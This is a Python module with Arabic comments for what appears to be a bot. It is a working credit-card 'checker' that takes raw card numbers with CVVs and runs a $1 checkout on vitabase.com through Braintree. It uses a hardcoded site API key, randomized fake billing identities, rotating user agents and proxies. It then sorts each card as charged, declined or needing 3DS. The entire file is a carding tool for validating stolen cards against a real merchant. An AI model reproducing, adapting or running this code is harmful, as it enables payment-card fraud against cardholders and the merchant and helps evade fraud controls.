"""braintree_engine.py — بوابة Braintree (vitabase.com) للبوت.
مدمج مع helpers + إصلاح تصنيف CHARGED/DECLINED.
"""
import asyncio
import base64
import json
import random
import re
import string
import time
import uuid

import requests

HTTP_TIMEOUT = (10, 25)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
]

PRODUCT_ID = 3298960
API_KEY = "d8761e2127e9a3342797abf0558b3569bb35d3f8836b9c80485ba250ee3aa744"

FIRST_NAMES = [
    "James", "John", "Robert", "Michael", "William", "David", "Richard",
    "Joseph", "Thomas", "Charles", "Emily", "Emma", "Olivia", "Ava",
]
LAST_NAMES = [
    "Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
    "Davis", "Wilson", "Taylor", "Anderson", "Thomas", "Jackson", "White",
]
STREETS = [
    "Main St", "Oak Ave", "Maple Dr", "Cedar Ln", "Pine Rd", "Elm St",
]
CITIES_STATES = [
    ("Phoenix", "AZ", "850"),
    ("Los Angeles", "CA", "900"),
    ("Houston", "TX", "770"),
    ("Chicago", "IL", "606"),
    ("Dallas", "TX", "752"),
]


# ═══════════════════════════════════════════════════════════════
# helpers مدمج — تصنيف ردود البوابة
# ═══════════════════════════════════════════════════════════════
CHARGED_KEYWORDS = [
    "charged", "success", "completed", "paid", "approved",
    "payment successful", "order success", "thank you",
]
DECLINED_KEYWORDS = [
    "declined", "insufficient", "do not honor", "card_declined",
    "invalid", "incorrect", "expired", "fraud", "generic_decline",
    "pickup_card", "restricted_card", "transaction_not_allowed",
    "cvv", "stolen", "lost_card",
]
ERROR_KEYWORDS = [
    "error", "exception", "timeout", "failed", "unavailable",
    "connection", "proxy", "bad_gateway", "gateway_timeout",
]
THREE_DS_KEYWORDS = [
    "3ds", "3d_secure", "authentication_required", "requires_action",
    "challenge", "action_required",
]


def _clean_msg(msg, limit=120):
    s = re.sub(r"<[^>]+>", " ", str(msg or ""))
    s = re.sub(r"\s+", " ", s).strip()
    if "{" in s:
        s = s.split("{", 1)[0].strip()
    return (s[:limit] if s else "Declined")


def classify_gate_response(text, status_hint="", code_hint=""):
    """يرجع (status, message, code).
    ترتيب صحيح: 3DS → declined → error → charged
    """
    if not text:
        return "declined", "Declined", "empty"
    low = text.lower()

    # 1) 3DS أولاً
    for kw in THREE_DS_KEYWORDS:
        if kw in low:
            return "3ds", _clean_msg(text), "3ds_required"

    # 2) Declined قبل charged (مهم!)
    for kw in DECLINED_KEYWORDS:
        if kw in low:
            return "declined", _clean_msg(text), "declined"

    # 3) Error
    for kw in ERROR_KEYWORDS:
        if kw in low:
            return "error", _clean_msg(text), "gateway_error"

    # 4) Charged أخيراً
    for kw in CHARGED_KEYWORDS:
        if kw in low:
            return "charged", _clean_msg(text), "charged"

    # 5) status_hint
    if status_hint == "charged":
        return "charged", _clean_msg(text), "charged"

    return "declined", _clean_msg(text), "unknown"


# ═══════════════════════════════════════════════════════════════
# مساعدات
# ═══════════════════════════════════════════════════════════════
def _rand_billing():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    email = "".join(random.choices(string.ascii_lowercase + string.digits, k=10)) + "@gmail.com"
    address = f"{random.randint(100, 99999)} {random.choice(STREETS)}"
    city, state, zip_prefix = random.choice(CITIES_STATES)
    postcode = zip_prefix + str(random.randint(10, 99))
    phone = "+1" + "".join(random.choices(string.digits, k=10))
    billing = {
        "first_name": first,
        "last_name": last,
        "company": "",
        "address_1": address,
        "address_2": "",
        "city": city,
        "state": state,
        "postcode": postcode,
        "country": "US",
        "email": email,
        "phone": phone,
    }
    shipping = {k: v for k, v in billing.items() if k not in ("email", "phone")}
    return billing, shipping


def _classify_checkout(result, http_status):
    """تصنيف رد Braintree — مع أولوية declined على charged."""
    if http_status >= 500:
        return "error", f"upstream_{http_status}", "upstream_5xx"
    if not isinstance(result, dict):
        return "declined", "invalid_checkout_response", "declined"

    if result.get("error") == "timeout":
        return "error", "checkout_timeout", "timeout"

    order = result.get("order") if isinstance(result.get("order"), dict) else {}

    err = result.get("error")
    if isinstance(err, dict):
        err_text = str(err.get("message") or err.get("description") or err.get("code") or "")
    else:
        err_text = str(err or "")

    msg_field = str(result.get("message") or result.get("msg") or "")

    # ✅ 1) إذا خطأ → declined (قبل أي شيء آخر)
    if err_text:
        combined = (err_text + " " + msg_field).lower()
        if any(k in combined for k in DECLINED_KEYWORDS):
            return "declined", _clean_msg(err_text or msg_field), "declined"
        if any(k in combined for k in ERROR_KEYWORDS):
            return "error", _clean_msg(err_text), "gateway_error"
        # خطأ بدون كلمات مفتاحية
        return "declined", _clean_msg(err_text), "declined"

    # ✅ 2) إذا message يحتوي declined → declined
    if msg_field:
        low_msg = msg_field.lower()
        if any(k in low_msg for k in DECLINED_KEYWORDS):
            return "declined", _clean_msg(msg_field), "declined"

    # ✅ 3) الآن فقط: success حقيقي → charged
    if (
        result.get("success") is True
        or result.get("status") in ("success", "completed", "processing", "paid")
        or result.get("order_id")
        or order.get("id")
        or result.get("payment_status") in ("paid", "completed", "success")
    ):
        oid = str(result.get("order_id") or order.get("id") or "")
        display = f"Charged $1 ({oid})" if oid else "Charged $1"
        return "charged", _clean_msg(display), "charged"

    # ✅ 4) fallback
    blob = json.dumps(result, default=str)
    text = f"{msg_field} {blob}"
    status, msg, code = classify_gate_response(text, status_hint="", code_hint="")
    return status, _clean_msg(msg), code


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


# ═══════════════════════════════════════════════════════════════
# BraintreeChecker
# ═══════════════════════════════════════════════════════════════
class BraintreeChecker:
    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=150.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (150s)",
                "price": "$1.00",
                "order": None,
                "elapsed": 150,
                "proxy": proxy or "direct",
                "site": "vitabase.com",
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.perf_counter()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": "$1.00",
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": "vitabase.com",
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        if len(yy) == 2:
            yy = "20" + yy[-2:]
        mm = mm.zfill(2)

        user_agent = random.choice(USER_AGENTS)
        session = requests.Session()
        session.trust_env = False
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}

        billing, shipping = _rand_billing()

        try:
            session.headers.update({
                "user-agent": user_agent,
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "accept-language": "en-US,en;q=0.9",
            })
            r1 = session.get("https://vitabase.com/product/digestive-enzyme", timeout=HTTP_TIMEOUT)
            if r1.status_code != 200:
                result["message"] = f"فشل الاتصال بالموقع: HTTP {r1.status_code}"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            api_headers = {
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://vitabase.com",
                "referer": "https://vitabase.com/product/digestive-enzyme",
                "user-agent": user_agent,
                "x-api-key": API_KEY,
            }
            create_resp = session.post(
                "https://vitabase.com/headless-api/cart/create",
                headers=api_headers,
                json={"user_id": "guest"},
                timeout=HTTP_TIMEOUT,
            )
            create_data = create_resp.json() if create_resp.text else {}
            cart_token = create_data.get("cart_token") or (create_data.get("data") or {}).get("cart_token")
            if not cart_token:
                result["message"] = "فشل إنشاء السلة"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            add_resp = session.post(
                "https://vitabase.com/headless-api/cart/add",
                headers=api_headers,
                json={
                    "cart_token": cart_token,
                    "product_id": PRODUCT_ID,
                    "quantity": 1,
                    "user_id": "guest",
                    "autoship_flag": False,
                },
                timeout=HTTP_TIMEOUT,
            )
            if add_resp.status_code not in (200, 201):
                result["message"] = f"فشل إضافة المنتج: HTTP {add_resp.status_code}"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            bt_resp = session.get(
                "https://vitabase.com/headless-api/braintree/client-token",
                headers=api_headers,
                timeout=HTTP_TIMEOUT,
            )
            if bt_resp.status_code != 200:
                result["message"] = f"فشل Braintree token"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result
            bt_data = bt_resp.json()
            client_token = bt_data.get("client_token")
            if not client_token:
                result["message"] = "لا يوجد Braintree token"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result
            if bt_data.get("require_captcha"):
                result["message"] = "الموقع يطلب CAPTCHA"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            try:
                decoded = json.loads(base64.b64decode(client_token))
                auth_fingerprint = decoded.get("authorizationFingerprint")
            except Exception as e:
                result["message"] = f"فشل فك token: {type(e).__name__}"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result
            if not auth_fingerprint:
                result["message"] = "لا يوجد authorizationFingerprint"
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            gql_headers = {
                "accept": "*/*",
                "authorization": f"Bearer {auth_fingerprint}",
                "braintree-version": "2018-05-10",
                "content-type": "application/json",
                "origin": "https://assets.braintreegateway.com",
                "referer": "https://assets.braintreegateway.com/",
                "user-agent": user_agent,
            }
            gql_payload = {
                "clientSdkMetadata": {
                    "source": "client",
                    "integration": "custom",
                    "sessionId": str(uuid.uuid4()),
                },
                "query": (
                    "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) "
                    "{ tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"
                ),
                "variables": {
                    "input": {
                        "creditCard": {
                            "number": cc,
                            "expirationMonth": mm,
                            "expirationYear": yy,
                            "cvv": cvv,
                        },
                        "options": {"validate": False},
                    },
                },
                "operationName": "TokenizeCreditCard",
            }
            gql_resp = session.post(
                "https://payments.braintree-api.com/graphql",
                headers=gql_headers,
                json=gql_payload,
                timeout=HTTP_TIMEOUT,
            )
            gql_json = gql_resp.json() if gql_resp.text else {}
            payment_nonce = (gql_json.get("data") or {}).get("tokenizeCreditCard", {}).get("token")
            if not payment_nonce:
                err_blob = json.dumps(gql_json, default=str)
                st, msg, code = classify_gate_response(err_blob)
                result["status"] = st.upper() if st in ("charged", "declined") else "DECLINED"
                result["message"] = _clean_msg(msg or "فشل tokenize")
                result["elapsed"] = int(time.perf_counter() - t0)
                return result

            checkout_headers = {
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://checkout.vitabase.com",
                "referer": "https://checkout.vitabase.com/",
                "user-agent": user_agent,
                "x-api-key": API_KEY,
            }
            checkout_payload = {
                "cart_token": cart_token,
                "payment_method": "braintree_cc",
                "shipping_method": "free_shipping",
                "shipping_method_id": "free_shipping",
                "shipping_method_title": "Free Shipping",
                "shipping_total": "0",
                "billing": billing,
                "shipping": shipping,
                "ship_to_different_address": 0,
                "line_items": [{"product_id": PRODUCT_ID, "quantity": 1, "autoship_flag": False}],
                "payment_nonce": payment_nonce,
            }
            co_resp = session.post(
                "https://vitabase.com/headless-api/checkout",
                headers=checkout_headers,
                json=checkout_payload,
                timeout=(10, 45),
            )
            try:
                co_json = co_resp.json() if co_resp.text else {}
            except json.JSONDecodeError:
                co_json = {"message": (co_resp.text or "")[:200]}

            status, msg, code = _classify_checkout(co_json, co_resp.status_code)

            # ✅ تحقق نهائي: إذا message فيه declined → declined
            if msg and any(k in msg.lower() for k in DECLINED_KEYWORDS):
                status = "declined"

            result["status"] = status.upper()
            result["message"] = msg
            if status == "charged":
                result["order"] = str(co_json.get("order_id") or (co_json.get("order") or {}).get("id") or "N/A")
            result["elapsed"] = int(time.perf_counter() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
            result["elapsed"] = int(time.perf_counter() - t0)
            return result
        except requests.RequestException as e:
            low = str(e).lower()
            if "proxy" in low or "tunnel" in low or "connect" in low:
                result["message"] = f"خطأ بروكسي: {str(e)[:80]}"
            else:
                result["message"] = f"فشل اتصال: {str(e)[:80]}"
            result["elapsed"] = int(time.perf_counter() - t0)
            return result
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}: {str(e)[:80]}"
            result["elapsed"] = int(time.perf_counter() - t0)
            return result
